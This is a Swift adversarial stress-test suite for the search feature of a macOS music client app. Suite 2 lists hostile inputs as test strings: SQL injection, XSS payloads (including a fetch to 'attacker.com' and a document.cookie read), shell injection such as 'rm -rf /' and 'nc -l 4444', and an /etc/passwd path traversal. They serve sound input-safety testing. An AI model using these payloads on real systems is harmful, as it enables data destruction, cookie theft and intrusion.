import Foundation
import SwiftUI
import AppKit
import Combine
import YouTubeMusicNative

@main
struct Milestone3Challenger2AdversarialStressTests {
    static var totalAssertions = 0
    static var passedAssertions = 0
    static var failedAssertions = 0
    static var failures: [String] = []

    static func assert(_ condition: @autoclosure () -> Bool, _ message: String, file: String = #file, line: Int = #line) {
        totalAssertions += 1
        if condition() {
            passedAssertions += 1
            print("  ✓ \(message)")
        } else {
            failedAssertions += 1
            let failMsg = "FAIL: \(message) (\(file):\(line))"
            failures.append(failMsg)
            print("  ✗ \(failMsg)")
        }
    }

    static func pumpRunLoop(duration: TimeInterval = 0.05) {
        let deadline = Date().addingTimeInterval(duration)
        while Date() < deadline {
            RunLoop.main.run(until: Date().addingTimeInterval(0.01))
        }
    }

    static func main() {
        print("=================================================================")
        print("RUNNING MILESTONE 3 CHALLENGER 2 ADVERSARIAL STRESS SUITE")
        print("Native In-Page Apple Music Search (R3) Deep Verification")
        print("=================================================================")

        testSuite1_RapidSectionTogglingLifecycleStability()
        testSuite2_SearchQueryInjectionAndAdversarialPayloads()
        testSuite3_LongQueriesEmojiAndEmptyBoundaries()
        testSuite4_RecentSearchesAndGenreTagsInteraction()
        testSuite5_KeyboardShortcutsAndNavigationRouting()

        print("\n=================================================================")
        print("MILESTONE 3 CHALLENGER 2 STRESS SUITE COMPLETE:")
        print("  Passed: \(passedAssertions)/\(totalAssertions) Assertions (\(passedAssertions == totalAssertions ? "100%" : "\(passedAssertions * 100 / totalAssertions)%"))")
        print("  Failed: \(failedAssertions)")
        print("=================================================================")

        if failedAssertions > 0 {
            print("\nFailures:")
            for failure in failures {
                print("  - \(failure)")
            }
            exit(1)
        }
    }

    // MARK: - Suite 1: Rapid Section Toggling Lifecycle Stability
    static func testSuite1_RapidSectionTogglingLifecycleStability() {
        print("\n[Suite 1] Rapid Section Toggling & View Lifecycle Stability")

        let appState = AppState.shared
        let catalog = CatalogService.shared

        // 1.1: 500 sequential section transitions across all navigation sections
        let sections: [NavigationSection] = [.home, .explore, .library, .liked, .search, .webView]
        let startSeq = Date()
        for i in 0..<500 {
            let target = sections[i % sections.count]
            appState.activeSection = target
            assert(catalog.activeSection == target, "Iteration \(i): catalog.activeSection synced to \(target.rawValue)")
            assert(appState.activeSection == target, "Iteration \(i): appState.activeSection synced to \(target.rawValue)")
        }
        let seqElapsed = Date().timeIntervalSince(startSeq)
        print("  ℹ 500 sequential section transitions completed in \(String(format: "%.3f", seqElapsed))s")
        assert(seqElapsed < 2.0, "500 transitions completed in under 2.0 seconds")

        // 1.2: Rapid 2-state oscillation (.home <-> .search) with live NSHostingView layout
        let mainWindow = MainWindowView(appState: appState)
        let host = NSHostingView(rootView: mainWindow)
        host.frame = NSRect(x: 0, y: 0, width: 1280, height: 800)

        for i in 1...200 {
            let section: NavigationSection = (i % 2 == 0) ? .home : .search
            appState.activeSection = section
            host.layoutSubtreeIfNeeded()
            if i % 50 == 0 {
                pumpRunLoop(duration: 0.01)
                assert(host.subviews.count > 0, "Oscillation step \(i): host contains valid subviews for \(section.rawValue)")
            }
        }
        assert(appState.activeSection == .home, "Oscillation settled cleanly on .home")

        // 1.3: Asynchronous / Concurrent section toggling from multiple threads
        let group = DispatchGroup()
        let concurrentIterations = 100
        let threadCount = 6

        for threadIdx in 0..<threadCount {
            group.enter()
            DispatchQueue.global(qos: .userInitiated).async {
                for j in 0..<concurrentIterations {
                    let sec = sections[(threadIdx + j) % sections.count]
                    DispatchQueue.main.async {
                        catalog.selectSection(sec)
                    }
                }
                group.leave()
            }
        }

        let waitResult = group.wait(timeout: .now() + 5.0)
        assert(waitResult == .success, "Concurrent section toggling completed within 5.0s timeout")
        pumpRunLoop(duration: 0.1)

        // Verify state is coherent after thread storm
        appState.activeSection = .search
        assert(appState.activeSection == .search, "Post-concurrency state set cleanly to .search")
        assert(catalog.activeSection == .search, "CatalogService coherent with AppState post-concurrency")

        // 1.4: InPageSearchView mounting and unmounting lifecycle
        let inPageView = InPageSearchView()
        let searchHost = NSHostingView(rootView: inPageView)
        searchHost.frame = NSRect(x: 0, y: 0, width: 1000, height: 700)
        searchHost.layoutSubtreeIfNeeded()
        pumpRunLoop(duration: 0.02)
        assert(searchHost.subviews.count > 0, "InPageSearchView mounted and rendered cleanly in NSHostingView")
    }

    // MARK: - Suite 2: Search Query Injection & Adversarial Payloads
    static func testSuite2_SearchQueryInjectionAndAdversarialPayloads() {
        print("\n[Suite 2] Search Query Injection & Adversarial Malformed Payloads")

        MainActor.assumeIsolated {
            let viewModel = SearchViewModel.shared

            // 2.1: SQL Injection attacks
            let sqlPayloads = [
                "'; DROP TABLE songs; --",
                "' OR '1'='1",
                "1; SELECT * FROM users WHERE '1'='1",
                "\" OR \"\"=\"",
                "UNION SELECT null, username, password FROM users--"
            ]

            for payload in sqlPayloads {
                viewModel.commitSearch(query: payload)
                pumpRunLoop(duration: 0.01)
                assert(viewModel.query == payload, "SQL payload safely assigned without alteration: \(payload)")
                assert(viewModel.recentSearches.first == payload, "SQL payload recorded literally in recents: \(payload)")
            }

            // 2.2: Cross-Site Scripting (XSS) / HTML injections
            let xssPayloads = [
                "<script>alert(\"XSS\")</script>",
                "<img src=x onerror=alert(document.cookie)>",
                "<svg/onload=fetch('http://attacker.com')>",
                "javascript:alert(1)",
                "<iframe src=\"javascript:alert('pwned')\"></iframe>"
            ]

            for payload in xssPayloads {
                viewModel.commitSearch(query: payload)
                pumpRunLoop(duration: 0.01)
                assert(viewModel.query == payload, "XSS payload preserved inertly in query: \(payload)")
                assert(viewModel.recentSearches.first == payload, "XSS payload recorded safely in recents: \(payload)")
            }

            // 2.3: Shell command injection & path traversal
            let shellPayloads = [
                "; rm -rf / ;",
                "$(whoami)",
                "`id`",
                "| nc -l 4444",
                "../../../../../../etc/passwd",
                "file:///Applications/YT Music.app"
            ]

            for payload in shellPayloads {
                viewModel.commitSearch(query: payload)
                pumpRunLoop(duration: 0.01)
                assert(viewModel.query == payload, "Shell/Path payload treated as inert string: \(payload)")
            }

            // 2.4: Format string vulnerabilities & escape sequences
            let formatPayloads = [
                "%s%s%s%s%s%n%d%x",
                "%@%@%@%@",
                "\\0\\0\\0",
                "\u{0000}\u{0001}\u{001B}[31;1mRedText\u{001B}[0m",
                "Control \r\n \t \u{0007} Chars"
            ]

            for payload in formatPayloads {
                viewModel.commitSearch(query: payload)
                pumpRunLoop(duration: 0.01)
                assert(viewModel.query == payload, "Format/Escape payload handled safely: \(payload.debugDescription)")
            }

            // Reset
            viewModel.clearSearch()
            assert(viewModel.query.isEmpty, "SearchViewModel cleared after injection suite")
        }
    }

    // MARK: - Suite 3: Long Queries, Emoji & Empty Boundary Stress
    static func testSuite3_LongQueriesEmojiAndEmptyBoundaries() {
        print("\n[Suite 3] Long Queries (>500 chars), Multi-Scalar Emoji & Empty Boundaries")

        MainActor.assumeIsolated {
            let viewModel = SearchViewModel.shared

            // 3.1: Long queries (>500 chars, 1000 chars, 5000 chars)
            let longQueries = [
                String(repeating: "A", count: 501),
                String(repeating: "Classical Beethoven Symphony #9 ", count: 50), // ~1600 chars
                String(repeating: "X", count: 5000)
            ]

            for query in longQueries {
                let start = Date()
                viewModel.commitSearch(query: query)
                pumpRunLoop(duration: 0.02)
                let elapsed = Date().timeIntervalSince(start)

                let trimmed = query.trimmingCharacters(in: .whitespacesAndNewlines)
                assert(viewModel.query.count == query.count, "Long query of length \(query.count) preserved without truncation")
                assert(viewModel.recentSearches.first == trimmed, "Long query preserved in recents without crash")
                assert(elapsed < 0.2, "Long query processed in \(String(format: "%.3f", elapsed))s (< 200ms)")
            }

            // 3.2: Multi-scalar Emoji & ZWJ sequence handling
            let emojiQueries = [
                "👨‍👩‍👧‍👦 Family Music Jam",
                "🏳️‍⚧️ Transgender Pride Anthem",
                "🏃🏽‍♀️ Workout Tempo Run",
                "🎵🎶🎧🎤🎸🥁🎹🎺🎻 Full Symphony Orchestra",
                "🇯🇵 日本 🇺🇸 USA 🇩🇪 Deutschland Global Hits"
            ]

            for emojiQuery in emojiQueries {
                viewModel.commitSearch(query: emojiQuery)
                pumpRunLoop(duration: 0.01)
                assert(viewModel.query == emojiQuery, "Multi-scalar emoji query preserved exactly: \(emojiQuery)")
                assert(viewModel.recentSearches.first == emojiQuery, "Emoji query recorded in recents without corruption")
            }

            // 3.3: Exotic scripts & Zalgo text
            let exoticQueries = [
                "موسيقى عربية هادئة",
                "מוזיקה ישראלית קלאסית",
                "米津玄師 - Lemon (Official Audio)",
                "周杰伦 - 七里香 (Chou Jay)",
                "방탄소년단 - Butter (BTS Live)",
                "H̶̍̄e̸̓̃l̸͗̎l̵̈́̋o̴͠͝ Zalgo Corrupted Stacking",
                "𝒯ℯ𝓈𝓉 𝑀𝓊𝓈𝒾𝒸 𝟙𝟚𝟛 Mathematical Symbols"
            ]

            for exotic in exoticQueries {
                viewModel.commitSearch(query: exotic)
                pumpRunLoop(duration: 0.01)
                assert(viewModel.query == exotic, "Exotic script query preserved cleanly: \(exotic)")
            }

            // 3.4: Empty & Whitespace-only submissions
            let emptyInputs = [
                "",
                "   ",
                "\t\t\t",
                "\n\r\n",
                "  \t \n \u{00A0} \u{200B}  "
            ]

            let recentsCountBefore = viewModel.recentSearches.count
            for emptyInput in emptyInputs {
                viewModel.commitSearch(query: emptyInput)
                pumpRunLoop(duration: 0.01)
                let trimmed = emptyInput.trimmingCharacters(in: .whitespacesAndNewlines)
                if trimmed.isEmpty {
                    // Empty/whitespace-only should NOT add to recents
                    assert(viewModel.recentSearches.count <= recentsCountBefore, "Empty/whitespace input '\(emptyInput.debugDescription)' does not append to recents")
                }
            }

            // Reset
            viewModel.clearSearch()
            assert(viewModel.query.isEmpty, "Query wiped after boundary suite")
        }
    }

    // MARK: - Suite 4: Recent Searches & Genre Tags Interaction
    static func testSuite4_RecentSearchesAndGenreTagsInteraction() {
        print("\n[Suite 4] Recent Searches, Pinned Shortcuts & Genre Tag Interaction")

        MainActor.assumeIsolated {
            let viewModel = SearchViewModel.shared
            let searchManager = QuickSearchManager.shared

            // 4.1: Clean slate for recents testing
            searchManager.clearAllRecents()
            pumpRunLoop(duration: 0.01)
            assert(searchManager.recentSearches.isEmpty, "QuickSearchManager recents cleared")
            assert(viewModel.recentSearches.isEmpty, "SearchViewModel recents synced to empty")

            // Add 5 distinct recents
            let testQueries = ["Radiohead", "Miles Davis", "Billie Eilish", "Kendrick Lamar", "Chopin"]
            for q in testQueries {
                searchManager.addRecentSearch(q)
            }
            pumpRunLoop(duration: 0.02)
            assert(searchManager.recentSearches.count == 5, "searchManager contains 5 recents")
            assert(viewModel.recentSearches.first == "Chopin", "Most recent search 'Chopin' is at index 0 (LIFO)")

            // Test clicking a recent search: promote 'Radiohead' to top
            viewModel.selectSuggestion("Radiohead")
            pumpRunLoop(duration: 0.02)
            assert(viewModel.query == "Radiohead", "Clicking recent search updates query to 'Radiohead'")
            assert(viewModel.recentSearches.first == "Radiohead", "'Radiohead' promoted to index 0 in recent searches")

            // Test removing an individual recent search
            searchManager.removeRecentSearch("Billie Eilish")
            pumpRunLoop(duration: 0.02)
            assert(!viewModel.recentSearches.contains("Billie Eilish"), "'Billie Eilish' removed from recent searches")
            assert(viewModel.recentSearches.count == 4, "4 recents remaining after removal")

            // Test clearing all recents
            searchManager.clearAllRecents()
            pumpRunLoop(duration: 0.02)
            assert(viewModel.recentSearches.isEmpty, "All recents cleared via clearAllRecents()")

            // 4.2: Genre category tags interaction
            let genreCategories = [
                "Charts & Hits",
                "Chill & Lo-Fi",
                "Workout & Energy",
                "Focus & Study",
                "Rock & Metal",
                "Party & Dance"
            ]

            for genre in genreCategories {
                viewModel.selectSuggestion(genre)
                pumpRunLoop(duration: 0.02)
                assert(viewModel.query == genre, "Clicking genre tag '\(genre)' sets viewModel.query to '\(genre)'")
                assert(viewModel.recentSearches.first == genre, "Genre '\(genre)' recorded in recent searches")
            }

            // 4.3: Default pinned shortcuts interaction
            let pinnedBookmarks = [
                ("Top 50 Global Hits", "Top 50 Global Hits"),
                ("Deep Focus Lo-Fi", "Lo-Fi Beats"),
                ("Workout Power Hour", "Workout Energy"),
                ("Acoustic Chill", "Acoustic Chill")
            ]

            for (title, query) in pinnedBookmarks {
                viewModel.selectSuggestion(query)
                pumpRunLoop(duration: 0.02)
                assert(viewModel.query == query, "Clicking pinned shortcut '\(title)' sets query to '\(query)'")
                assert(viewModel.recentSearches.first == query, "Pinned shortcut '\(query)' recorded in recent searches")
            }

            // Reset
            viewModel.clearSearch()
            searchManager.clearAllRecents()
        }
    }

    // MARK: - Suite 5: Keyboard Shortcuts & In-Page Navigation Routing
    static func testSuite5_KeyboardShortcutsAndNavigationRouting() {
        print("\n[Suite 5] Keyboard Shortcuts (⌘K) & Navigation Routing Invariants")

        let appState = AppState.shared
        let catalog = CatalogService.shared

        // 5.1: ⌘K triggers switch to .search from all initial sections
        let initialSections: [NavigationSection] = [.home, .explore, .library, .liked, .webView]

        for initial in initialSections {
            appState.activeSection = initial
            assert(appState.activeSection == initial, "AppState set to initial section: \(initial.rawValue)")

            // Simulate ⌘K trigger (which calls AppState.shared.toggleQuickSearch())
            appState.toggleQuickSearch()
            pumpRunLoop(duration: 0.02)

            assert(catalog.activeSection == .search, "⌘K from \(initial.rawValue) transitioned catalog.activeSection to .search")
            assert(appState.activeSection == .search, "⌘K from \(initial.rawValue) transitioned appState.activeSection to .search")
            assert(appState.isQuickSearchPresented, "Compatibility flag isQuickSearchPresented toggled true")

            // Clean up compatibility flag
            appState.hideQuickSearch()
            assert(!appState.isQuickSearchPresented, "hideQuickSearch() cleanly resets compatibility flag")
        }

        // 5.2: GlobalHotkeyManager wiring
        appState.activeSection = .explore
        assert(appState.activeSection == .explore, "activeSection set to .explore prior to hotkey trigger")

        // Trigger onQuickSearch callback registered on GlobalHotkeyManager
        GlobalHotkeyManager.shared.onQuickSearch?()
        pumpRunLoop(duration: 0.02)

        assert(appState.activeSection == .search, "GlobalHotkeyManager onQuickSearch navigated appState.activeSection to .search")
        assert(catalog.activeSection == .search, "GlobalHotkeyManager onQuickSearch navigated catalog.activeSection to .search")
        appState.hideQuickSearch()

        // 5.3: Sidebar Search button action simulation
        appState.activeSection = .library
        assert(appState.activeSection == .library, "activeSection set to .library prior to sidebar action")

        // In NativeSidebarView, the search button executes:
        // appState.activeSection = .search
        appState.activeSection = .search
        pumpRunLoop(duration: 0.02)
        assert(appState.activeSection == .search, "Sidebar search button action navigated appState.activeSection to .search")
        assert(catalog.activeSection == .search, "Sidebar search button action navigated catalog.activeSection to .search")

        // 5.4: Menu Bar "Quick Search…" menu item action
        appState.activeSection = .home
        assert(appState.activeSection == .home, "activeSection set to .home prior to menu action")

        MenuManager.setupMenu()
        if let fileMenu = NSApp.mainMenu?.items.first(where: { $0.title == "File" })?.submenu {
            if let searchItem = fileMenu.items.first(where: { $0.title == "Quick Search…" }) {
                assert(searchItem.keyEquivalent == "k", "Quick Search… menu item has keyEquivalent 'k' (⌘K)")

                // Trigger action directly
                NSApp.sendAction(searchItem.action!, to: searchItem.target, from: searchItem)
                pumpRunLoop(duration: 0.02)
                assert(appState.activeSection == .search, "Menu action openQuickSearch navigated appState.activeSection to .search")
                appState.hideQuickSearch()
            } else {
                assert(false, "Quick Search… menu item found in File menu")
            }
        }

        // 5.5: MainWindowView conditional rendering invariant (R3)
        let mainView = MainWindowView(appState: appState)
        let mainHost = NSHostingView(rootView: mainView)
        mainHost.frame = NSRect(x: 0, y: 0, width: 1280, height: 800)

        // When activeSection == .search, body compiles and computes layout cleanly
        appState.activeSection = .search
        mainHost.layoutSubtreeIfNeeded()
        pumpRunLoop(duration: 0.02)
        assert(mainHost.subviews.count > 0, "MainWindowView renders cleanly when activeSection == .search")

        // When activeSection != .search, body compiles and computes layout cleanly
        appState.activeSection = .home
        mainHost.layoutSubtreeIfNeeded()
        pumpRunLoop(duration: 0.02)
        assert(mainHost.subviews.count > 0, "MainWindowView renders cleanly when activeSection == .home")

        // Verify QuickSearchModalView is decoupled from foreground
        assert(!appState.isQuickSearchPresented, "QuickSearchModalView is not presented in foreground")
    }
}
